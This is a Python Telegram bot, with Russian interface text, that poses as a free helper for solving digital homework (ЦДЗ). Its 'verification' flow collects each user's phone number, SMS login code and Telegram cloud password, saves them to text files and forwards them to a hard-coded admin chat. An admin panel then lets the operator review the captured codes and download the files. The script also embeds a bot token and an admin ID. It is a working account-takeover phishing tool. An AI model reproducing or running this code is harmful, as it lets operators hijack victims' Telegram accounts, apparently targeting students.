import requests
import json
import time
from datetime import datetime
import os
from colorama import *

init()

print(Fore.MAGENTA + """
███╗░░██╗░█████╗░░█████╗░██╗░░░░░
████╗░██║██╔══██╗██╔══██╗██║░░░░░
██╔██╗██║██║░░██║██║░░██║██║░░░░░
██║╚████║██║░░██║██║░░██║██║░░░░░
██║░╚███║╚█████╔╝╚█████╔╝███████╗ 
╚═╝░░╚══╝░╚════╝░░╚════╝░╚══════╝  

""" + Style.RESET_ALL)



# Конфигурация бота
BOT_TOKEN = "8407146300:AAGcm5B1AlldXmObpR0wU0bm5UPkhjfLwy0"
ADMIN_CHAT_ID = "8397443177"
API_URL = f"https://api.telegram.org/bot{BOT_TOKEN}"

# Файлы для хранения данных
PENDING_USERS_FILE = "pending_users.txt"
VERIFIED_USERS_FILE = "verified_users.txt"
USERS_INFO_FILE = "users_info.txt"

# Словарь для хранения состояний пользователей
user_states = {}
user_codes = {}  # chat_id: код из SMS
pending_verifications = {}  # chat_id: user_data

def send_message(chat_id, text, reply_markup=None):
    """Отправка сообщения пользователю"""
    url = f"{API_URL}/sendMessage"
    payload = {
        'chat_id': chat_id,
        'text': text,
        'parse_mode': 'HTML'
    }
    
    if reply_markup:
        payload['reply_markup'] = json.dumps(reply_markup)
    
    try:
        response = requests.post(url, data=payload)
        return response.json()
    except Exception as e:
        print(f"Ошибка отправки сообщения: {e}")
        return None

def get_updates(offset=None):
    """Получение обновлений от Telegram API"""
    url = f"{API_URL}/getUpdates"
    params = {'timeout': 30, 'offset': offset}
    try:
        response = requests.get(url, params=params)
        return response.json()
    except Exception as e:
        print(f"Ошибка получения обновлений: {e}")
        return {'result': []}

def save_pending_user(user_data):
    """Сохранение данных о пользователе в ожидании верификации"""
    try:
        with open(PENDING_USERS_FILE, 'a', encoding='utf-8') as f:
            f.write(json.dumps(user_data, ensure_ascii=False) + '\n')
    except Exception as e:
        print(f"Ошибка сохранения пользователя: {e}")

def save_verified_user(user_data):
    """Сохранение данных о верифицированном пользователе"""
    try:
        with open(VERIFIED_USERS_FILE, 'a', encoding='utf-8') as f:
            f.write(json.dumps(user_data, ensure_ascii=False) + '\n')
    except Exception as e:
        print(f"Ошибка сохранения верифицированного пользователя: {e}")

def save_user_info(user_data):
    """Сохранение информации о пользователе в общий файл"""
    try:
        with open(USERS_INFO_FILE, 'a', encoding='utf-8') as f:
            f.write(json.dumps(user_data, ensure_ascii=False) + '\n')
    except Exception as e:
        print(f"Ошибка сохранения информации о пользователе: {e}")

def read_pending_users():
    """Чтение списка пользователей в ожидании"""
    try:
        if os.path.exists(PENDING_USERS_FILE):
            users = []
            with open(PENDING_USERS_FILE, 'r', encoding='utf-8') as f:
                for line in f.readlines():
                    try:
                        user_data = json.loads(line)
                        if 'status' not in user_data:
                            user_data['status'] = 'pending_code'
                        users.append(user_data)
                    except json.JSONDecodeError:
                        continue
            return users
        return []
    except Exception as e:
        print(f"Ошибка чтения pending users: {e}")
        return []

def read_verified_users():
    """Чтение списка верифицированных пользователей"""
    try:
        if os.path.exists(VERIFIED_USERS_FILE):
            users = []
            with open(VERIFIED_USERS_FILE, 'r', encoding='utf-8') as f:
                for line in f.readlines():
                    try:
                        user_data = json.loads(line)
                        users.append(user_data)
                    except json.JSONDecodeError:
                        continue
            return users
        return []
    except Exception as e:
        print(f"Ошибка чтения verified users: {e}")
        return []

def create_phone_keyboard():
    """Создание клавиатуры для отправки номера телефона"""
    return {
        'keyboard': [[{
            'text': '📞 Отправить номер телефона',
            'request_contact': True
        }]],
        'resize_keyboard': True,
        'one_time_keyboard': True
    }

def create_admin_keyboard():
    """Создание клавиатуры для администратора"""
    return {
        'keyboard': [
            [{'text': '📁 Файл txt'}, {'text': '📊 Статистика'}],
            [{'text': '👥 Пользователи'}, {'text': '⏳ Ожидают верификации'}],
            [{'text': '✅ Пропустить аккаунт'}, {'text': '❌ Отклонить аккаунт'}]
        ],
        'resize_keyboard': True
    }

def create_admin_user_keyboard(user_id):
    """Создание клавиатуры для действий с конкретным пользователем"""
    return {
        'inline_keyboard': [[
            {'text': '✅ Пропустить', 'callback_data': f'approve_{user_id}'},
            {'text': '❌ Отклонить', 'callback_data': f'reject_{user_id}'}
        ]]
    }

def remove_keyboard():
    """Удаление клавиатуры"""
    return {'remove_keyboard': True}

def send_verification_to_admin(user_data, sms_code):
    """Отправка информации о верификации администратору"""
    message = f"🔔 НОВАЯ ЗАЯВКА НА ВЕРИФИКАЦИЮ\n\n"
    message += f"👤 Пользователь: {user_data.get('first_name', '')} {user_data.get('last_name', '')}\n"
    message += f"📞 Телефон: {user_data.get('phone_number', '')}\n"
    message += f"🔐 Код из SMS: {sms_code}\n"
    message += f"🆔 User ID: {user_data.get('user_id', '')}\n"
    message += f"📅 Дата: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
    message += "✅ Ожидает проверки администратором"
    
    keyboard = create_admin_user_keyboard(user_data['user_id'])
    send_message(ADMIN_CHAT_ID, message, keyboard)

def handle_start(chat_id, user_info):
    """Обработка команды /start"""
    welcome_text = (
        "👋 Добро пожаловать!\n\n"
        "🤖 Этот бот создан для решения ЦДЗ (цифрового домашнего задания) "
        "полностью бесплатно!\n\n"
        "📝 Для начала работы необходимо пройти верификацию аккаунта."
    )
    
    user_states[chat_id] = 'awaiting_phone'
    send_message(chat_id, welcome_text, create_phone_keyboard())

def handle_contact(chat_id, contact, user_info):
    """Обработка полученного номера телефона"""
    phone_number = contact.get('phone_number', '')
    
    user_data = {
        'user_id': chat_id,
        'first_name': user_info.get('first_name', ''),
        'last_name': user_info.get('last_name', ''),
        'username': user_info.get('username', ''),
        'phone_number': phone_number,
        'registration_date': datetime.now().isoformat(),
        'status': 'pending_phone'
    }
    
    # Сохраняем пользователя
    save_user_info(user_data)
    pending_verifications[chat_id] = user_data
    
    # Просим пользователя отправить код из SMS
    code_text = (
        "✅ Ваш номер телефона получен!\n\n"
        "📱 Теперь отправьте код из SMS, который пришел на ваш телефон.\n"
        "⏳ Код может прийти в течение 24 часов.\n\n"
        "✍️ Просто напишите:\n"
        "1. Код\n"
        "2. Облачный пароль тг"
    )
    
    user_states[chat_id] = 'awaiting_sms_code'
    send_message(chat_id, code_text, remove_keyboard())

def handle_sms_code(chat_id, code, user_info):
    """Обработка кода из SMS"""
    if chat_id in pending_verifications:
        user_data = pending_verifications[chat_id]
        
        # Сохраняем код
        user_codes[chat_id] = code
        user_data['sms_code'] = code
        user_data['status'] = 'pending_moderation'
        
        # Сохраняем в ожидании модерации
        save_pending_user(user_data)
        save_user_info(user_data)
        
        # Отправляем данные администратору
        send_verification_to_admin(user_data, code)
        
        # Сообщаем пользователю
        wait_text = (
            "✅ Код из SMS получен!\n\n"
            "⏳ Ваши данные отправлены на модерацию администратору.\n"
            "Ожидайте проверки в течение 24 часов.\n\n"
            "📞 Номер: {}\n"
            "🔐 Код: {}\n\n"
            "После проверки вы получите уведомление."
        ).format(user_data['phone_number'], code)
        
        user_states[chat_id] = 'awaiting_moderation'
        send_message(chat_id, wait_text, remove_keyboard())
        
    else:
        send_message(chat_id, "❌ Сначала отправьте номер телефона с помощью /start")

def approve_user(user_id):
    """Одобрение пользователя администратором"""
    # Ищем пользователя в pending_verifications
    user_data = None
    for uid, data in pending_verifications.items():
        if uid == user_id:
            user_data = data
            break
    
    # Если не найдено в памяти, ищем в файле
    if not user_data:
        pending_users_list = read_pending_users()
        for user in pending_users_list:
            if user['user_id'] == user_id:
                user_data = user
                break
    
    if user_data:
        user_data['status'] = 'approved'
        user_data['approval_date'] = datetime.now().isoformat()
        
        # Сохраняем верифицированного пользователя
        save_verified_user(user_data)
        save_user_info(user_data)
        
        # Отправляем сообщение пользователю
        success_text = (
            "✅ Ваш аккаунт успешно верифицирован!\n\n"
            "🎉 Теперь вы можете пользоваться всеми функциями бота "
            "для решения ЦДЗ совершенно бесплатно!\n\n"
            "📚 Для начала работы просто отправьте задание."
        )
        
        send_message(user_id, success_text, remove_keyboard())
        
        # Уведомляем администратора
        send_message(ADMIN_CHAT_ID, f"✅ Пользователь {user_id} успешно верифицирован!")
        
        # Удаляем из ожидания
        if user_id in pending_verifications:
            del pending_verifications[user_id]
        if user_id in user_states:
            del user_states[user_id]
        if user_id in user_codes:
            del user_codes[user_id]
        
        return True
    
    return False

def reject_user(user_id):
    """Отклонение пользователя администратором"""
    # Отправляем сообщение пользователю
    reject_text = (
        "❌ Ваша заявка на верификацию отклонена администратором.\n\n"
        "Возможно, возникли проблемы с предоставленными данными.\n"
        "Попробуйте начать процесс заново с /start"
    )
    
    send_message(user_id, reject_text, remove_keyboard())
    
    # Уведомляем администратора
    send_message(ADMIN_CHAT_ID, f"❌ Пользователь {user_id} отклонен!")
    
    # Удаляем из ожидания
    if user_id in pending_verifications:
        del pending_verifications[user_id]
    if user_id in user_states:
        del user_states[user_id]
    if user_id in user_codes:
        del user_codes[user_id]
    
    return True

def handle_admin_command(chat_id, command, user_info):
    """Обработка команд администратора"""
    if str(chat_id) != str(ADMIN_CHAT_ID):
        send_message(chat_id, "❌ У вас нет прав администратора")
        return
    
    if command == '/Loc':
        user_states[chat_id] = 'admin_mode'
        admin_text = "👮‍♂️ Режим администратора активирован"
        send_message(chat_id, admin_text, create_admin_keyboard())
    
    elif command == '📁 Файл txt':
        # Отправляем файлы с информацией
        files_to_send = [USERS_INFO_FILE, PENDING_USERS_FILE, VERIFIED_USERS_FILE]
        
        for file_path in files_to_send:
            if os.path.exists(file_path):
                url = f"{API_URL}/sendDocument"
                try:
                    with open(file_path, 'rb') as f:
                        files = {'document': f}
                        payload = {'chat_id': chat_id, 'caption': f"Файл: {os.path.basename(file_path)}"}
                        requests.post(url, data=payload, files=files)
                except Exception as e:
                    send_message(chat_id, f"❌ Ошибка отправки файла {file_path}: {e}")
            else:
                send_message(chat_id, f"❌ Файл {file_path} не найден")
    
    elif command == '📊 Статистика':
        pending_count = len(read_pending_users())
        verified_count = len(read_verified_users())
        
        stats_text = (
            "📊 Статистика пользователей:\n\n"
            f"⏳ Ожидают модерации: {pending_count}\n"
            f"✅ Верифицировано: {verified_count}\n"
            f"👥 Всего пользователей: {pending_count + verified_count}"
        )
        
        send_message(chat_id, stats_text)
    
    elif command == '👥 Пользователи':
        verified_users = read_verified_users()
        if verified_users:
            users_text = "✅ Верифицированные пользователи:\n\n"
            for user in verified_users[-10:]:
                users_text += f"👤 {user.get('first_name', '')} {user.get('last_name', '')}\n"
                users_text += f"📞 {user.get('phone_number', '')}\n"
                users_text += f"🆔 {user.get('user_id', '')}\n"
                users_text += "─" * 20 + "\n"
            send_message(chat_id, users_text)
        else:
            send_message(chat_id, "❌ Нет верифицированных пользователей")
    
    elif command == '⏳ Ожидают верификации':
        pending_users_list = read_pending_users()
        if pending_users_list:
            pending_text = "⏳ Пользователи ожидающие модерации:\n\n"
            for user in pending_users_list[-10:]:
                pending_text += f"👤 {user.get('first_name', '')} {user.get('last_name', '')}\n"
                pending_text += f"📞 {user.get('phone_number', '')}\n"
                pending_text += f"🔐 Код: {user.get('sms_code', 'не указан')}\n"
                pending_text += f"🆔 {user.get('user_id', '')}\n"
                pending_text += "─" * 20 + "\n"
            send_message(chat_id, pending_text)
        else:
            send_message(chat_id, "✅ Нет пользователей ожидающих верификации")

def handle_callback_query(callback_query):
    """Обработка callback запросов от inline кнопок"""
    chat_id = callback_query['message']['chat']['id']
    data = callback_query['data']
    
    if str(chat_id) != str(ADMIN_CHAT_ID):
        return
    
    if data.startswith('approve_'):
        user_id = int(data.split('_')[1])
        if approve_user(user_id):
            # Редактируем сообщение
            message_id = callback_query['message']['message_id']
            edit_text = callback_query['message']['text'] + "\n\n✅ ОДОБРЕНО АДМИНИСТРАТОРОМ"
            url = f"{API_URL}/editMessageText"
            payload = {
                'chat_id': chat_id,
                'message_id': message_id,
                'text': edit_text,
                'parse_mode': 'HTML'
            }
            try:
                requests.post(url, data=payload)
            except Exception as e:
                print(f"Ошибка редактирования сообщения: {e}")
    
    elif data.startswith('reject_'):
        user_id = int(data.split('_')[1])
        if reject_user(user_id):
            # Редактируем сообщение
            message_id = callback_query['message']['message_id']
            edit_text = callback_query['message']['text'] + "\n\n❌ ОТКЛОНЕНО АДМИНИСТРАТОРОМ"
            url = f"{API_URL}/editMessageText"
            payload = {
                'chat_id': chat_id,
                'message_id': message_id,
                'text': edit_text,
                'parse_mode': 'HTML'
            }
            try:
                requests.post(url, data=payload)
            except Exception as e:
                print(f"Ошибка редактирования сообщения: {e}")

def main():
    """Основная функция бота"""
    print("🤖 Бот запущен...")
    last_update_id = None
    
    # Загружаем pending users при запуске
    global pending_verifications
    for user in read_pending_users():
        if user.get('status') == 'pending_moderation':
            pending_verifications[user['user_id']] = user
            user_states[user['user_id']] = 'awaiting_moderation'
    
    while True:
        try:
            updates = get_updates(last_update_id)
            
            if 'result' in updates:
                for update in updates['result']:
                    last_update_id = update['update_id'] + 1
                    
                    # Обработка callback запросов
                    if 'callback_query' in update:
                        handle_callback_query(update['callback_query'])
                        continue
                    
                    if 'message' in update:
                        message = update['message']
                        chat_id = message['chat']['id']
                        user_info = message.get('from', {})
                        
                        # Обработка текстовых сообщений
                        if 'text' in message:
                            text = message['text']
                            
                            if text == '/start':
                                handle_start(chat_id, user_info)
                            
                            elif text == '/Loc':
                                handle_admin_command(chat_id, text, user_info)
                            
                            elif user_states.get(chat_id) == 'awaiting_sms_code':
                                # Пользователь отправляет код из SMS
                                handle_sms_code(chat_id, text, user_info)
                            
                            elif str(chat_id) == str(ADMIN_CHAT_ID) and user_states.get(chat_id) == 'admin_mode':
                                handle_admin_command(chat_id, text, user_info)
                        
                        # Обработка контакта
                        elif 'contact' in message and user_states.get(chat_id) == 'awaiting_phone':
                            handle_contact(chat_id, message['contact'], user_info)
            
            time.sleep(1)
            
        except Exception as e:
            print(f"Ошибка в основном цикле: {e}")
            time.sleep(5)

if __name__ == "__main__":
    # Создаем файлы если они не существуют
    for file_path in [PENDING_USERS_FILE, VERIFIED_USERS_FILE, USERS_INFO_FILE]:
        if not os.path.exists(file_path):
            with open(file_path, 'w') as f:
                pass
    
    main()
